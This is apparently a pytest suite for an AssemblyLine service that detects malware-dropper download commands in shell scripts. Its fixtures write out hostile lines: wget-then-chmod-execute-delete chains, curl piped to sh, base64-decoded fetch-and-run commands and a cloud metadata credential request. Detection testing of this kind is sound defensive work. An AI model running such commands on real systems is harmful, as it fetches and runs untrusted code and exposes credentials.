"""Service behaviour: sections, heuristics and uri/ emission limits."""

import json
import os
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pytest

os.environ.setdefault("SERVICE_MANIFEST_PATH", str(Path(__file__).resolve().parent.parent / "service_manifest.yml"))

from assemblyline_v4_service.common.task import MaxExtractedExceeded  # noqa: E402

from dropperurls.service import DropperURLs  # noqa: E402

DEFAULTS = {"emit_uris": True, "max_uris": 50, "tag_non_http": True}


class Request(SimpleNamespace):
    def __init__(self, path: Path, params: dict, fail_after: int | None = None) -> None:
        super().__init__(file_path=str(path), result=None, emitted=[], params={**DEFAULTS, **params},
                         fail_after=fail_after)

    def get_param(self, name: str) -> Any:
        return self.params[name]

    def get_uri_metadata(self, url: str) -> dict:
        return {"method": "GET"}

    def add_extracted_uri(self, description: str, url: str, params: Any = None) -> bool:
        if self.fail_after is not None and len(self.emitted) >= self.fail_after:
            raise MaxExtractedExceeded("limit")
        self.emitted.append((url, params))
        return True


def run(tmp_path: Path, script: bytes, config: dict | None = None, fail_after: int | None = None,
        file_type: str = "code/shell", **params: Any):
    path = tmp_path / "script.sh"
    path.write_bytes(script)
    service = DropperURLs(config or {})
    service.start()
    request = Request(path, params, fail_after)
    request.file_type = file_type
    service.execute(request)  # type: ignore[arg-type]
    return request


def script_with(n: int) -> bytes:
    return "".join(f"wget http://198.51.100.{i}/p{i}\n" for i in range(1, n + 1)).encode()


def sections(request: Request) -> list:
    """Every section, the table first and its subsections after it."""
    out = []
    for section in request.result.sections:
        out.append(section)
        out.extend(section.subsections)
    return out


def titles(request: Request) -> list[str]:
    return [s.title_text for s in sections(request)]


def statuses(request: Request) -> dict[str, str]:
    return {r["URL"]: r["Status"] for r in json.loads(request.result.sections[0].body)}


def heuristic_ids(request: Request) -> list[int]:
    return sorted(s.heuristic.heur_id for s in sections(request) if s.heuristic)


def test_benign_script_gives_an_empty_result(tmp_path):
    request = run(tmp_path, b"#!/bin/sh\necho hello\n")
    assert request.result.sections == [] and request.emitted == []


def test_loader_raises_all_four_heuristics_and_emits_uris(tmp_path):
    script = (b"wget http://198.51.100.7/a; wget http://198.51.100.7/b; wget http://198.51.100.7/c; "
              b"chmod 777 a; ./a; rm -rf a\n")
    request = run(tmp_path, script)
    assert heuristic_ids(request) == [1, 2, 3, 4]
    chain = next(s for s in sections(request) if s.heuristic and s.heuristic.heur_id == 3)
    assert set(chain.heuristic.signatures) == {"chmod_777", "exec_downloaded", "self_delete"}
    assert [u for u, _ in request.emitted] == ["http://198.51.100.7/a", "http://198.51.100.7/b", "http://198.51.100.7/c"]
    assert request.emitted[0][1] == {"method": "GET"}  # stored URI metadata travels with the uri/ file


def test_each_url_is_listed_once(tmp_path):
    script = (b"wget http://198.51.100.7/a; wget http://198.51.100.7/b; wget http://198.51.100.7/c\n"
              b"wget $(echo aHR0cDovLzE5OC41MS4xMDAuNC9iLnNo | base64 -d)\n")
    request = run(tmp_path, script)
    assert len(request.result.sections) == 1  # one table; heuristic sections are its subsections
    for section in sections(request)[1:]:
        assert "http://" not in section.body  # URLs live only in the table


def test_emission_respects_max_uris_and_reports_the_rest(tmp_path):
    request = run(tmp_path, script_with(5), max_uris=2)
    assert len(request.emitted) == 2
    status = statuses(request)
    assert status["http://198.51.100.1/p1"] == "emitted for download"
    assert status["http://198.51.100.5/p5"] == "not emitted: limit (max_uris=2)"


def test_max_uris_is_capped_by_the_service_limit(tmp_path):
    request = run(tmp_path, script_with(5), config={"max_uris_limit": 3}, max_uris=50)
    assert len(request.emitted) == 3


def test_negative_max_uris_emits_nothing(tmp_path):
    request = run(tmp_path, script_with(2), max_uris=-1)
    assert request.emitted == []
    assert set(statuses(request).values()) == {"not emitted: limit (max_uris=0)"}


def test_extracted_file_limit_reports_every_url_not_emitted(tmp_path):
    # AssemblyLine refuses the third uri/ file: URLs 3 and 4 (inside max_uris) and 5 (beyond it)
    # must all be reported as not emitted.
    request = run(tmp_path, script_with(5), fail_after=2, max_uris=4)
    assert len(request.emitted) == 2
    status = statuses(request)
    assert status["http://198.51.100.3/p3"] == "not emitted: AssemblyLine extracted-file limit"
    for i in (4, 5):
        assert status[f"http://198.51.100.{i}/p{i}"].startswith("not emitted")


def test_emit_uris_off_still_reports_findings(tmp_path):
    request = run(tmp_path, script_with(1), emit_uris=False)
    assert request.emitted == []
    assert titles(request) == ["Download commands (1 URL(s))", "Payload fetched from bare IP address"]
    assert statuses(request) == {"http://198.51.100.1/p1": "not emitted: emit_uris is off"}


@pytest.mark.parametrize("tag_non_http,expected", [(True, True), (False, False)])
def test_non_http_urls_are_tagged_only_when_asked(tmp_path, tag_non_http, expected):
    request = run(tmp_path, b"tftp -g -r mips.bin 192.0.2.5\n", tag_non_http=tag_non_http)
    uris = request.result.sections[0].tags.get("network.static.uri", [])
    assert ("tftp://192.0.2.5/mips.bin" in uris) is expected
    assert statuses(request) == {"tftp://192.0.2.5/mips.bin": "not emitted: URLDownloader fetches only HTTP(S)"}
    assert request.emitted == []


def test_how_found_and_status_columns(tmp_path):
    script = b'CB=http://198.51.100.70\nwget "$CB/a"\nwget http://198.51.100.71/$(uname -m)\n'
    request = run(tmp_path, script)
    rows = {r["URL"]: (r["How found"], r["Status"]) for r in json.loads(request.result.sections[0].body)}
    assert rows == {"http://198.51.100.70/a": ("variable", "emitted for download"),
                    "http://198.51.100.71/$(uname": ("literal", "not emitted: unresolved")}
    assert [u for u, _ in request.emitted] == ["http://198.51.100.70/a"]
    assert request.result.sections[0].tags.get("network.static.uri") == ["http://198.51.100.70/a"]


def test_encoded_urls_raise_heuristic_5_and_plain_ones_do_not(tmp_path):
    assert 5 in heuristic_ids(run(tmp_path, b"wget $(echo aHR0cDovLzE5OC41MS4xMDAuNC9iLnNo | base64 -d)\n"))
    assert 5 not in heuristic_ids(run(tmp_path, b"wget http://198.51.100.4/b.sh\n"))


def test_piped_base64_chain_raises_heuristic_3_and_5(tmp_path):
    import base64
    inner = b"wget http://198.51.100.7/arm; chmod +x arm; ./arm; rm arm\n"
    encoded = base64.b64encode(inner)
    request = run(tmp_path, b"echo " + encoded + b" | base64 -d | sh\n")
    assert {3, 5} <= set(heuristic_ids(request))


def test_local_addresses_are_listed_but_never_emitted_or_tagged(tmp_path):
    script = (b"curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/\n"
              b"wget http://127.0.0.1/health\nwget http://198.51.100.9/x\n")
    request = run(tmp_path, script)
    assert statuses(request) == {
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/": "not emitted: local address",
        "http://127.0.0.1/health": "not emitted: local address",
        "http://198.51.100.9/x": "emitted for download",
    }
    assert [u for u, _ in request.emitted] == ["http://198.51.100.9/x"]
    tags = request.result.sections[0].tags
    assert tags.get("network.static.ip") == ["198.51.100.9"]
    assert tags.get("network.static.uri") == ["http://198.51.100.9/x"]


def test_only_local_addresses_raise_nothing_but_heuristic_1(tmp_path):
    request = run(tmp_path, b"wget http://127.0.0.1/a; wget http://127.0.0.1/b; wget http://127.0.0.1/c\n")
    assert heuristic_ids(request) == [1]


def test_download_piped_to_a_shell_raises_heuristic_6(tmp_path):
    request = run(tmp_path, b"curl -fsSL http://198.51.100.4/i.sh | sh\n")
    assert heuristic_ids(request) == [1, 4, 6]
    section = next(s for s in sections(request) if s.heuristic and s.heuristic.heur_id == 6)
    assert section.heuristic.score == 100
    assert request.emitted[0][0] == "http://198.51.100.4/i.sh"


def test_a_plain_download_does_not_raise_heuristic_6(tmp_path):
    assert 6 not in heuristic_ids(run(tmp_path, b"curl -fsSL http://198.51.100.4/i.sh -o i.sh\nsh i.sh\n"))
    assert 6 not in heuristic_ids(run(tmp_path, b"# curl http://198.51.100.4/i.sh | sh\nwget http://198.51.100.4/a\n"))


def test_heuristic_6_stands_alone_when_no_url_is_written_out(tmp_path):
    request = run(tmp_path, b'sh -c "$(curl -fsSL "$INSTALL_URL")"\n')
    assert [s.title_text for s in request.result.sections] == ["Downloaded content executed directly"]
    assert request.emitted == []


def test_installer_with_prose_and_cleanup_commands_scores_nothing_for_the_chain(tmp_path):
    script = (b"#!/bin/sh\n# curl https://example.com/install.sh | sh for a quick start\n"
              b'need_cmd rm\ncurl -fsSL https://example.com/tool.tgz -o "$tmp/tool.tgz"\n'
              b'tar xzf "$tmp/tool.tgz"\nchmod +x "$bin/tool"\n"$bin/tool" --version\nrm -rf "$tmp"\n')
    request = run(tmp_path, script)
    assert heuristic_ids(request) == [1]


def test_documentation_describes_commands_without_running_them(tmp_path):
    doc = b"# Install\n\n    curl -fsSL http://198.51.100.4/i.sh | sh\n"
    assert 6 in heuristic_ids(run(tmp_path, doc, file_type="code/shell"))
    request = run(tmp_path, doc, file_type="code/markdown")
    assert 6 not in heuristic_ids(request)
    assert statuses(request) == {"http://198.51.100.4/i.sh": "emitted for download"}


# ---- Settings -----------------------------------------------------------------------------

def make(config: dict | None = None) -> DropperURLs:
    service = DropperURLs(config or {})
    service.start()
    return service


@pytest.mark.parametrize("value,expected", [("many", 200), (None, 200), ([], 200), (True, 200), (-5, 0),
                                            (10**9, 1000), ("7", 7), (7.0, 7), (7.5, 200), (float("nan"), 200)])
def test_bad_max_uris_limit_never_stops_the_service(value, expected):
    assert make({"max_uris_limit": value}).max_uris_limit == expected


def test_limit_zero_emits_nothing(tmp_path):
    request = run(tmp_path, script_with(2), config={"max_uris_limit": 0})
    assert request.emitted == []
    assert set(statuses(request).values()) == {"not emitted: limit (max_uris=0)"}


@pytest.mark.parametrize("value", ["lots", None, [], 2.5, float("inf")])
def test_bad_max_uris_param_falls_back_to_the_default_and_the_task_runs(tmp_path, value):
    request = run(tmp_path, script_with(60), max_uris=value)
    assert len(request.emitted) == 50


def test_bad_max_uris_param_default_is_held_to_the_service_limit(tmp_path):
    request = run(tmp_path, script_with(8), config={"max_uris_limit": 3}, max_uris="lots")
    assert len(request.emitted) == 3


def test_bad_boolean_params_fall_back_to_their_defaults(tmp_path):
    request = run(tmp_path, script_with(1), emit_uris="maybe", tag_non_http=object())
    assert len(request.emitted) == 1


def test_string_booleans_are_understood(tmp_path):
    assert run(tmp_path, script_with(1), emit_uris="false").emitted == []


def test_tool_version_changes_with_a_setting_and_ignores_secrets():
    base = make().get_tool_version()
    assert base and base.startswith("cfg-")
    assert make().get_tool_version() == base
    assert make({"max_uris_limit": 5}).get_tool_version() != base
    assert make({"excluded_domains": ["example.com"]}).get_tool_version() != base
    assert make({"api_key": "one"}).get_tool_version() == make({"api_key": "two"}).get_tool_version()


def test_code_defaults_match_the_manifest():
    import yaml

    from dropperurls.service import CONFIG_DEFAULTS, PARAM_DEFAULTS

    manifest = yaml.safe_load((Path(__file__).resolve().parent.parent / "service_manifest.yml").read_text())
    assert manifest["config"] == CONFIG_DEFAULTS
    params = {p["name"]: p for p in manifest["submission_params"]}
    assert {name: p["default"] for name, p in params.items()} == PARAM_DEFAULTS
    assert all(p["value"] == p["default"] for p in params.values())


# ---- excluded_networks and excluded_domains -------------------------------------------------

EXCLUDED = "not emitted: excluded by service settings"


def test_excluded_network_is_listed_but_never_emitted_or_tagged(tmp_path):
    script = b"wget http://192.0.2.3/a\nwget http://198.51.100.9/x\n"
    request = run(tmp_path, script, config={"excluded_networks": ["192.0.2.0/24", "2001:db8::/32"]})
    assert statuses(request) == {"http://192.0.2.3/a": EXCLUDED, "http://198.51.100.9/x": "emitted for download"}
    assert [u for u, _ in request.emitted] == ["http://198.51.100.9/x"]
    tags = request.result.sections[0].tags
    assert tags.get("network.static.uri") == ["http://198.51.100.9/x"]
    assert tags.get("network.static.ip") == ["198.51.100.9"]


def test_excluded_domain_covers_subdomains_only(tmp_path):
    script = (b"wget http://files.corp.example.org/a\nwget http://corp.example.org/b\n"
              b"wget http://notcorp.example.org/c\nwget http://CORP.example.org/d\n")
    request = run(tmp_path, script, config={"excluded_domains": [" Corp.Example.org "]})
    status = statuses(request)
    assert status["http://files.corp.example.org/a"] == EXCLUDED
    assert status["http://corp.example.org/b"] == EXCLUDED
    assert status["http://CORP.example.org/d"] == EXCLUDED
    assert status["http://notcorp.example.org/c"] == "emitted for download"
    assert [u for u, _ in request.emitted] == ["http://notcorp.example.org/c"]
    assert request.result.sections[0].tags.get("network.static.domain") == ["notcorp.example.org"]


def test_excluded_hosts_do_not_count_toward_heuristics_2_and_4(tmp_path):
    script = b"wget http://192.0.2.5/a\nwget http://192.0.2.5/b\nwget http://192.0.2.5/c\n"
    assert heuristic_ids(run(tmp_path, script)) == [1, 2, 4]
    request = run(tmp_path, script, config={"excluded_networks": ["192.0.2.0/24"]})
    assert heuristic_ids(request) == [1]
    assert request.emitted == []


def test_excluded_urls_do_not_use_up_the_max_uris_budget(tmp_path):
    script = b"wget http://192.0.2.1/a\nwget http://198.51.100.1/b\nwget http://198.51.100.2/c\n"
    request = run(tmp_path, script, config={"excluded_networks": ["192.0.2.0/24"]}, max_uris=1)
    assert [u for u, _ in request.emitted] == ["http://198.51.100.1/b"]


def test_excluded_networks_given_as_a_comma_separated_string_and_bad_entries_skipped(tmp_path):
    config = {"excluded_networks": "192.0.2.0/24, not-a-network, 300.1.1.1/8, 203.0.113.7", "excluded_domains": 5}
    service = make(config)
    assert len(service.exclusions.networks) == 2 and service.exclusions.domains == set()
    script = b"wget http://192.0.2.9/a\nwget http://203.0.113.7/b\nwget http://198.51.100.1/c\n"
    request = run(tmp_path, script, config=config)
    assert [u for u, _ in request.emitted] == ["http://198.51.100.1/c"]


def test_exclusion_applies_to_non_http_urls_too(tmp_path):
    request = run(tmp_path, b"tftp -g -r mips.bin 192.0.2.9\n", config={"excluded_networks": ["192.0.2.0/24"]})
    assert statuses(request) == {"tftp://192.0.2.9/mips.bin": EXCLUDED}
    assert "network.static.uri" not in request.result.sections[0].tags


def test_local_address_status_wins_over_exclusion(tmp_path):
    request = run(tmp_path, b"wget http://127.0.0.1/a\n", config={"excluded_networks": ["127.0.0.0/8"]})
    assert statuses(request) == {"http://127.0.0.1/a": "not emitted: local address"}


def test_exclusions_match_ipv6_networks_case_and_trailing_dots():
    from dropperurls.analysis import Exclusions

    exclusions = Exclusions(["2001:db8::/32", "192.0.2.7"], ["*.Corp.Example.org."])
    assert exclusions.excludes("http://[2001:db8::5]/v6")
    assert not exclusions.excludes("http://[2001:db9::5]/v6")
    assert exclusions.excludes("http://192.0.2.7/a") and not exclusions.excludes("http://192.0.2.8/a")
    assert exclusions.matches("FILES.corp.example.org.") and not exclusions.matches("example.org")
    assert not Exclusions().matches("192.0.2.7")
